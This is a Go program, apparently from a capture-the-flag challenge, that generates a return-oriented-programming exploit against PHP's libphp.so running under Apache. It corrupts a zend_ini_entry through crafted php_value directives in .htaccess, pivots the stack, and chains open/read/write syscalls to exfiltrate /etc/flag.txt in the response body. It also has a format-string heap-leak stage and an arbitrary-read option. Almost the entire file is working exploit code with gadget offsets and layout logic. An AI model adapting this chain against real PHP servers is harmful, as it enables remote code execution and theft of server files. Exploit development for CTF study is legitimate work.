// Command chainbuild lays out the ROP chain for challenge 26 (Den gode gamle web
// server) inside the 24-byte values of consecutive php_value directives, and writes
// the spec.json that tmp/lab/mkht2.py turns into htdocs/.htaccess.
//
// The corrupted zend_ini_entry is called as on_modify(entry, mh_arg1, mh_arg2,
// mh_arg3) from zend_restore_ini_entry_cb, which loads rip from entry+0x08, rdx
// from entry+0x10, r8 from entry+0x20 and rsi from entry+0x30, with rdi = rax =
// entry. One one-byte-displaced 56-byte chunk therefore gives a call with three
// argument registers chosen from our cookie text.
//
// Two stages are supported:
//
//	-leak   call php_printf(entry): the entry's own bytes are the format string and
//	        the varargs come from entry+0x30/+0x10, so the reply body confirms
//	        execution and prints heap bytes.
//	-chain  call a "mov rsp,rdi; ret" pivot, which puts the stack pointer inside the
//	        entry, so the following chunks are the return chain. It ends in
//	        open/read/write through the syscall gadget, so the flag comes back in the
//	        reply body.
package main

import (
	"encoding/hex"
	"encoding/json"
	"flag"
	"fmt"
	"os"
	"strconv"
	"strings"
)

// Offset inside /libphp.so. Verified against tmp/libphp.asm and bin/gadgethunt.
const (
	offPhpPrintf = 0x63bca0
	offPivotRSP  = 0x6398e2 // mov %rdi,%rsp; ... jmp *%r8
	offRet       = 0x17801a
	offPopRDI    = 0x19ce02
	offPopRSI    = 0x18b8f6
	offPopRDX    = 0x1942ce
	offPopRAX    = 0x1ac033
	offSyscall   = 0x274f7a
)

// Layout of one php_value string chunk: the allocator's 8-byte header, then the
// zend_string refcount (0), hash h (8) and len (0x18 = 24) words, then 24 bytes of
// our text. A run of values is contiguous with this stride.
const (
	chunkStride  = 56
	valueTextOff = 32
)

func main() {
	base := flag.Uint64("base", 0x7ffff3a00000, "libphp.so base (ASLR-off lab default)")
	heap := flag.Uint64("heap", 0x555555800000, "address of value 0's chunk start in the persistent heap")
	flag.IntVar(&stride, "stride", chunkStride, "bytes from one php_value string to the next; the lab's own entry cluster measures 0x68")
	flag.IntVar(&valueLen, "vlen", 24, "stored length of each php_value string; raising it widens the controllable run inside one stride from 24 bytes to the whole run")
	flag.IntVar(&fillByte, "fill", 0, "byte that fills a chain value's untouched bytes; a non-zero value stops Apache storing the string as empty when its first word is a pointer with zero high bytes")
	flag.Int64Var(&valuePtr, "value-ptr", -1, "address to store as the corrupted entry's value string; PHP prints that string in the Content-Type charset, which turns the entry into an arbitrary read")
	flag.IntVar(&valuePtrOff, "value-ptr-off", 0x28, "entry offset that holds the value string pointer PHP prints as the output charset")
	flag.IntVar(&valOff, "voff", valueTextOff, "offset of a value's 24 text bytes from its chunk start")
	flag.StringVar(&flagPath, "flag-path", "/etc/flag.txt", "file to read")
	flag.IntVar(&ptrBytes, "ptrbytes", 8, "bytes of each pointer written into a php_value; 6 keeps the value NUL-free where the two zero high bytes would sit")
	flag.IntVar(&entryShift, "entry-shift", 0, "move the whole chain this many bytes forward inside the corrupted entry")
	fd := flag.Int("fd", 3, "descriptor the read() syscall uses after open()")
	bufOff := flag.Uint64("buf", 0, "absolute read() buffer; 0 means derive it from -buf-value")
	pathValue := flag.Int("path-value", 20, "cookie value that carries -flag-path")
	bufValue := flag.Int("buf-value", 22, "cookie value that receives read()")
	out := flag.String("out", "tmp/lab/spec.json", "spec.json to write")
	outHex := flag.String("out-hex", "", "also write this layout as one -ckseq hex string here")
	count := flag.Int("count", 26, "number of php_value lines to emit")
	stage := flag.String("stage", "leak", "leak or chain")
	str := flag.Uint64("str", 0, "absolute address of the /etc/flag.txt string; 0 means derive it")
	toff := flag.Int("text-off", 32, "offset of the value text inside the entry")
	valsFile := flag.String("vals", "", "file of measured per-value text addresses, one hex per line; replaces the stride model")
	flag.Parse()

	if *valsFile != "" {
		t, err := readVals(*valsFile)
		if err != nil {
			fmt.Fprintf(os.Stderr, "vals: %v\n", err)
			os.Exit(1)
		}
		valTable = t
	}
	textOff = *toff
	// entry0 is the absolute address that entry-relative offset 0 names. Without a measured
	// table it follows from -heap, -voff and -text-off; with one, the table decides where each
	// value's 24 text bytes live and the stride model is unused. It has to be derived after
	// textOff is set, or every word is aimed textOff bytes away from the value it targets.
	entry0 = *heap + uint64(valOff) - uint64(textOff)

	b := *base
	// Value i's 24 text bytes sit at heap+32+56*i under the stride model: eight allocator
	// header bytes, then the zend_string refcount, hash and length. So a path or buffer parked
	// in a known value is addressed from the heap base alone, and the chain needs -base for
	// code and -heap for data, which the two sweeps resolve one after the other. With -vals the
	// same two addresses come from the measured table instead.
	strAddr = *str
	if strAddr == 0 {
		strAddr = addrFor(*pathValue)
	}
	buf := *bufOff
	if buf == 0 {
		buf = addrFor(*bufValue)
	}
	spec := map[string]any{"len": valueLen, "count": *count, "values": map[string]string{}}
	vals := spec["values"].(map[string]string)
	if *str == 0 {
		putBytes(vals, int(strAddr-entry0), []byte(flagPath))
	}

	switch *stage {
	case "leak":
		// entry+0x00 is php_printf's format string (rdi = entry) and entry+0x08 is
		// the pointer the call jumps through. The varargs come from the call site:
		// rsi = entry+0x30 and rdx = entry+0x10, so a "%s" prints heap text from
		// those addresses and "%d" prints one of their words.
		vals["0"] = "%s%d%s"
		putAbs(vals, 8, b+offPhpPrintf)
	case "chain":
		// Chunk 0: rip -> the pivot that moves rsp into the entry. The pivot also
		// loads r8 from entry+0x40 and finishes with jmp *%r8, so that word has to
		// be a "ret": it pops entry+0x48, which is where the chain starts.
		//
		// zend_restore_ini_entry_cb only calls on_modify when entry->modified is
		// non-zero. Decompiled from the challenge's own libphp.so, the gate reads
		// byte 0x46 of the entry, and the call is
		// on_modify(entry, entry[0x30], entry[0x10], entry[0x18], entry[0x20], stage).
		// The word at +0x40 is the "ret" pointer the pivot jumps through, whose top
		// four bytes are zero, so modified has to be raised inside it explicitly.
		putAbs(vals, 8, b+offPivotRSP)
		putAbs(vals, 0x40, (b+offRet) | (uint64(modifiedByte) << 48))
		if valuePtr >= 0 {
			putAbs(vals, valuePtrOff, uint64(valuePtr))
		}
		words := []uint64{
			b + offPopRDI, strAddr, // rdi = path
			b + offPopRSI, 0, // rsi = flags O_RDONLY
			b + offPopRAX, 2, // rax = SYS_open
			b + offSyscall, 0,
			b + offPopRAX, 0, // rax = SYS_read
			b + offPopRDI, uint64(*fd), // rdi = fd from the open above
			b + offPopRSI, buf, // rsi = buffer
			b + offPopRDX, 64, // rdx = length
			b + offSyscall, 0,
			b + offPopRAX, 1, // rax = SYS_write
			b + offPopRDI, 1, // rdi = stdout
			b + offPopRSI, buf, // rsi = buffer holding the flag
			b + offPopRDX, 64,
			b + offSyscall, 0,
			b + offRet, 0,
		}
		// The pivot leaves rsp at entry+0x48, so the chain starts there and then
		// runs straight through the following value chunks.
		for i, w := range words {
			putAbs(vals, 0x48+i*8, w)
		}
	}

	data, err := json.Marshal(spec)
	if err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}
	// -out-hex also writes the same layout as one long byte string for labfuzz's
	// -ckseq, which slices cklen bytes per filler cookie value. The value strings are
	// already the per-chunk text, so the chain is their concatenation in chunk order;
	// chunks that got no word are filled so the slice indices keep lining up.
	if *outHex != "" {
		var sb strings.Builder
		for i := 0; i < *count; i++ {
			v := vals[fmt.Sprint(i)]
			switch {
			case v == "":
				v = strings.Repeat("43", valueLen) // 'C', the labfuzz default -ckchar
			default:
				if _, err := hex.DecodeString(v); err != nil {
					v = hex.EncodeToString([]byte(v))
				}
			}
			sb.WriteString(v)
		}
		if err := os.WriteFile(*outHex, []byte(sb.String()), 0o644); err != nil {
			fmt.Fprintln(os.Stderr, err)
			os.Exit(1)
		}
		fmt.Printf("wrote -ckseq hex (%d bytes of text) to %s\n", sb.Len()/2, *outHex)
	}
	if err := os.WriteFile(*out, data, 0o644); err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}
	fmt.Printf("stage=%s base=%#x wrote %s (%d values)\n", *stage, b, *out, len(vals))
	for k, v := range vals {
		fmt.Printf("  value[%s] = %s\n", k, v)
	}
}

// strAddr is where the "/etc/flag.txt" string lives: one of the cookie values we
// send, at a fixed offset from the entry once the layout is measured.
var strAddr uint64

// valueLen is the stored length of each php_value string, which is also how many bytes of
// one stride the ini text controls. At the lab's default of 24 the remaining bytes of a
// 0x68 stride belong to the allocator header, so a ret chain that walks 8 bytes per pop
// loses part of every stride; a longer value makes the run contiguous.
var valueLen = 24

// fillByte fills the bytes of a chain value that no chain word touches. Zeros there make
// Apache store a value whose text begins with a pointer's two zero high bytes as an empty
// string, which is what forces the 500 response.
var fillByte = 0

// valuePtr, when set, becomes the corrupted entry's value string pointer. PHP prints that
// string as the response Content-Type charset, so the entry reads any address back to us.
var valuePtr int64 = -1

// valuePtrOff is the entry offset holding that pointer in zend_ini_entry.
var valuePtrOff = 0x28

// stride and valOff describe where one php_value's 24 text bytes sit relative to the
// previous one's. The defaults are the allocator's 56-byte small bin with a 32-byte
// header; the lab's own entry cluster measured 0x60-0x70 apart and name-length
// dependent, so both are flags and -vals replaces them entirely.
var (
	stride = chunkStride
	valOff = valueTextOff
)

// valTable holds the measured absolute address of each value's 24 text bytes, in cookie
// value order. heap.php's needle search over [heap] produced it: for the lab it is the
// pair cluster at 0x555555914eb8, where a value and its orig_value sit 0x20 apart. When
// it is set, a chain word is placed by searching the table rather than by dividing by a
// stride, which is what makes the layout survive names of different lengths.
var valTable []uint64

// entry0 is the absolute address that entry-relative offset 0 names, so a word aimed at
// entry-relative N is placed at entry0+N.
var entry0 uint64

// readVals reads a measured value table: one address per line, in value order, as hex
// with an optional "L " letter prefix so a heap.php dump can be trimmed by hand. Blank
// lines and # comments are ignored.
func readVals(path string) ([]uint64, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		return nil, err
	}
	var out []uint64
	for _, line := range strings.Split(string(data), "\n") {
		line = strings.TrimSpace(line)
		if i := strings.IndexByte(line, '#'); i >= 0 {
			line = strings.TrimSpace(line[:i])
		}
		if line == "" {
			continue
		}
		if f := strings.Fields(line); len(f) > 1 {
			line = f[len(f)-1]
		}
		line = strings.TrimPrefix(line, "0x")
		x, err := strconv.ParseUint(line, 16, 64)
		if err != nil {
			return nil, fmt.Errorf("line %q: %w", line, err)
		}
		out = append(out, x)
	}
	if len(out) == 0 {
		return nil, fmt.Errorf("no addresses in %s", path)
	}
	return out, nil
}

// addrFor is where value i's text starts: the measured table when there is one, the
// stride model otherwise. Under the stride model value i's text sits one textOff past
// what entry-relative offset 0 names, then stride*i further along.
func addrFor(i int) uint64 {
	if len(valTable) > 0 && i < len(valTable) {
		return valTable[i]
	}
	return entry0 + uint64(textOff) + uint64(stride)*uint64(i)
}

// place maps an absolute address to the cookie value that carries it and the byte offset
// inside that value's 24 text bytes.
func place(addr uint64) (string, int, bool) {
	if len(valTable) > 0 {
		for i, v := range valTable {
			if addr >= v && addr < v+uint64(valueLen) {
				return fmt.Sprint(i), int(addr - v), true
			}
		}
		return "", 0, false
	}
	pos := int(addr) - int(entry0) + textOff - valOff
	chunk, off := pos/stride, pos%stride
	if off < valOff || off >= valOff+valueLen {
		return "", 0, false
	}
	return fmt.Sprint(chunk), off - valOff, true
}

// textOff is the offset of the 24 value bytes inside the 56-byte entry chunk, so a
// word aimed at entry+N lands in the value text only when N%56 is in [textOff,
// textOff+24). The measured value is 32; the flag lets the same chain work if a
// later layout measurement says otherwise.
var textOff = 32

// entryShift moves the whole chain forward inside the entry, which is the axis to sweep
// when the field offsets are right but the entry begins a few value chunks earlier or
// later than the model assumes.
var entryShift int

// modifiedByte is what the chain writes to entry+0x44, the zend_ini_entry modified flag
// that gates the on_modify call. It shares the word at +0x40 with the "ret" pointer.
var modifiedByte = 1

// flagPath is the file the chain reads, set from -flag-path.
var flagPath string

// putAbs writes one word at an entry-relative offset into the php_value string that
// covers it, and putBytes writes a byte string there, used for the flag path that open()
// later points at. Both go through writeSpan, so the same chain works under the stride
// model and against a -vals table: the span may split across two values only when the
// next value's text begins exactly where the previous one's ends.
// ptrBytes is how many bytes of a pointer the value text carries. Apache truncates a
// php_value string at its first NUL, so the two zero high bytes of a canonical x86-64
// pointer cost two bytes of the stored string each time. With -ptrbytes 6 the chain
// writes only the six significant bytes and lets the next two come from the pool bytes
// that follow the stored string, which keeps each value's text NUL-free.
var ptrBytes = 8

func putAbs(vals map[string]string, entryN int, x uint64) {
	s := make([]byte, ptrBytes)
	for i := 0; i < ptrBytes; i++ {
		s[i] = byte(x >> (8 * i))
	}
	writeSpan(vals, entry0+uint64(entryN+entryShift), s)
}

func putBytes(vals map[string]string, entryN int, s []byte) {
	writeSpan(vals, entry0+uint64(entryN+entryShift), s)
}

// writeSpan lays bytes down starting at an absolute address, taking each byte's value
// index and offset from place. Bytes that fall outside any value's 24 text bytes are
// left alone, which is what keeps the chain inside the cookie text.
func writeSpan(vals map[string]string, addr uint64, s []byte) {
	for k := 0; k < len(s); {
		key, off, ok := place(addr + uint64(k))
		if !ok {
			return
		}
		n := valueLen - off
		if n > len(s)-k {
			n = len(s) - k
		}
		v := make([]byte, valueLen)
		if fillByte != 0 {
			for i := range v {
				v[i] = byte(fillByte)
			}
		}
		if cur, ok := vals[key]; ok && cur != "" {
			// Values are written as hex, but the leak stage stores the format string as
			// plain text, so accept either spelling.
			if b, err := hex.DecodeString(cur); err == nil {
				copy(v, b)
			} else {
				copy(v, []byte(cur))
			}
		}
		copy(v[off:], s[k:k+n])
		vals[key] = hex.EncodeToString(v)
		k += n
	}
}
